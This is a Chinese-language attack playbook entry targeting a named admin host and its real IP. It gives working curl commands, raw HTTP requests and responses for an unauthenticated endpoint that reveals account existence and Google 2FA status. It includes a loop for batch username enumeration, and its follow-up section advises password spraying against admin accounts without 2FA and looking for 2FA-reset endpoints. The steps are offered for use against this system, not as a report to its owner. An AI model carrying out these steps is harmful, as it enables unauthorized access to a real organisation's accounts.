# Spring Boot public 命名空间：check_google_secret 匿名泄露账号存在性 + Google 2FA 状态

## 0. 前置条件
- 443 直连目标源站，**Host/SNI 必须是真实后台 vhost**（本例 sys.aurenix-admin.com → 18.163.130.179:443）；其它 Host 只回 SafeLine WAF 404 页。
- 无需任何 Cookie / token / 会话，全新连接即可。
- 本机若为 TUN / fake-IP / 全局代理，curl 必须 `--noproxy '*'` 并用 `--resolve` 钉真实 IP；先做负控（192.0.2.123:443 应超时）再下结论。
- 契约来源：前端 umi bundle（本例 /umi.1c464269.js，2,081,443B）登录页在用户输入账号后先调此接口取 2FA 状态，函数体：
  `(0,a.W)("/api/core/v1/user/public/check_google_secret",{method:"POST",data:{loginName:oe}})`
  —— 看到这个调用即可确认接口路径与请求体结构。

## 1. 基线
```bash
VHOST=sys.aurenix-admin.com
IP=<真实 A 记录 IP>

curl -sk --noproxy '*' --resolve $VHOST:443:$IP \
  "https://$VHOST/" -o base.html \
  -w 'code=%{http_code} size=%{size_download}\n'
# 本例：200 / 6293B / md5 68df911b8bbbed18
```

## 2. 主利用点：匿名查账号存在性 + 2FA 绑定状态
```bash
curl -sk --noproxy '*' --resolve $VHOST:443:$IP \
  -X POST "https://$VHOST/api/core/v1/user/public/check_google_secret" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  --data-binary '{"loginName":"admin"}' \
  -o gs.json -w 'code=%{http_code} size=%{size_download}\n'
# 本例：200 / 137B
```

原始请求：
```http
POST /api/core/v1/user/public/check_google_secret HTTP/1.1
Host: sys.aurenix-admin.com
Content-Type: application/json
Content-Length: 20
Connection: close

{"loginName":"admin"}
```

原始响应：
```http
HTTP/1.1 200 OK
Content-Type: application/json;charset=UTF-8

{"code":"200","timestamp":"<ts>","errorMsg":"SUCCESS","data":{"userGoogleSecretFlag":"1","needGoogleSecretFlag":"1"}}
```

字段判读：
| 字段 | 值 | 含义 |
|---|---|---|
| code | "200" | 查询成功（账号存在） |
| data.userGoogleSecretFlag | "1" / "0" | 该账号是否已绑定 Google 二次验证 |
| data.needGoogleSecretFlag | "1" / "0" | 登录流程是否要求输入动态码 |

## 3. 必做对照：证明是命名空间放行，不是拦截器失效
```bash
curl -sk --noproxy '*' --resolve $VHOST:443:$IP "https://$VHOST/api/actuator/env"
# 200 / 97B  {"code":"300","errorCode":"300000","errorMsg":"token错误"}

curl -sk --noproxy '*' --resolve $VHOST:443:$IP "https://$VHOST/api/v2/api-docs"
# 404 / 143B（Spring 默认错误页）
```
结论边界：token 拦截器真实存在且对 /api/actuator/*、/api/v3/* 生效；泄露面仅限于 public / permission_none 命名空间（含本接口，以及 kb 706 记录的 dict/public/list、config/public/list、doc.html）。

## 4. 批量探测（放量前必须先做阴性对照）
```bash
# 第 0 步：阴性对照（本实例未完成，务必补）
curl -sk --noproxy '*' --resolve $VHOST:443:$IP \
  -X POST "https://$VHOST/api/core/v1/user/public/check_google_secret" \
  -H 'Content-Type: application/json' \
  --data-binary '{"loginName":"zz_probe_not_exist_9f3a"}'

# 只有在“不存在”与“存在”的响应可区分时，才能批量：
while read -r u; do
  printf '%-24s ' "$u"
  curl -sk --noproxy '*' --resolve $VHOST:443:$IP \
    -X POST "https://$VHOST/api/core/v1/user/public/check_google_secret" \
    -H 'Content-Type: application/json' \
    --data-binary "{\"loginName\":\"$u\"}" -w '\n'
  sleep 1.5
done < users.txt
```

## 5. 影响与后续动作
- 泄露内容：账号是否存在、是否绑定 Google 2FA。**不含口令、邮箱、手机号、业务数据。**
- 2FA=1：口令喷洒收益极低，转找 2FA 重置/绑定/解绑接口（优先看同一 user/public 命名空间），或后端 token 泄漏面。
- 2FA=0：可对 admin / 运维类账号做小字典喷洒，注意频控与风控。
- 与条目 706 配合：706 提供 /api/doc.html 文档 UI 与 dict/config public 读取面，可用来发现更多同命名空间接口。

## 6. 失败排查
| 现象 | 原因 |
|---|---|
| 404 / WAF 页面（非 6293B 首页） | Host/SNI 不对，或域名解析到 CDN |
| 本地 200 但内容杂乱 | TUN / fake-IP 假响应，加 `--noproxy '*'` 并跑负控 |
| 400 / 媒体类型错误 | 漏 `Content-Type: application/json`，或 body 不是 JSON 对象 |
| 返回 code=300「token错误」 | 该路径不在放行名单，目标版本/网关配置不同，不是接口不存在 |
| 返回 code=500 且 errorMsg 带业务文案 | 参数名可能不是 loginName，回到前端 bundle 找真实字段名 |

## 7. 证据边界（诚实标注）
- 已直接观测：admin 存在且已开 Google 2FA（userGoogleSecretFlag=1 / needGoogleSecretFlag=1，200/137B）。
- **未完成**：对不存在的 loginName 的阴性对照（预算终止）。因此“可作为用户名枚举 oracle”是据字段结构推断，写报告时应表述为“可匿名查询指定账号的 2FA 状态”，枚举能力需补阴性对照后才能定论。
- 证伪条件：若任意不存在的 loginName 也返回同一 data 结构，则枚举结论不成立，只剩“匿名查询 2FA 状态”。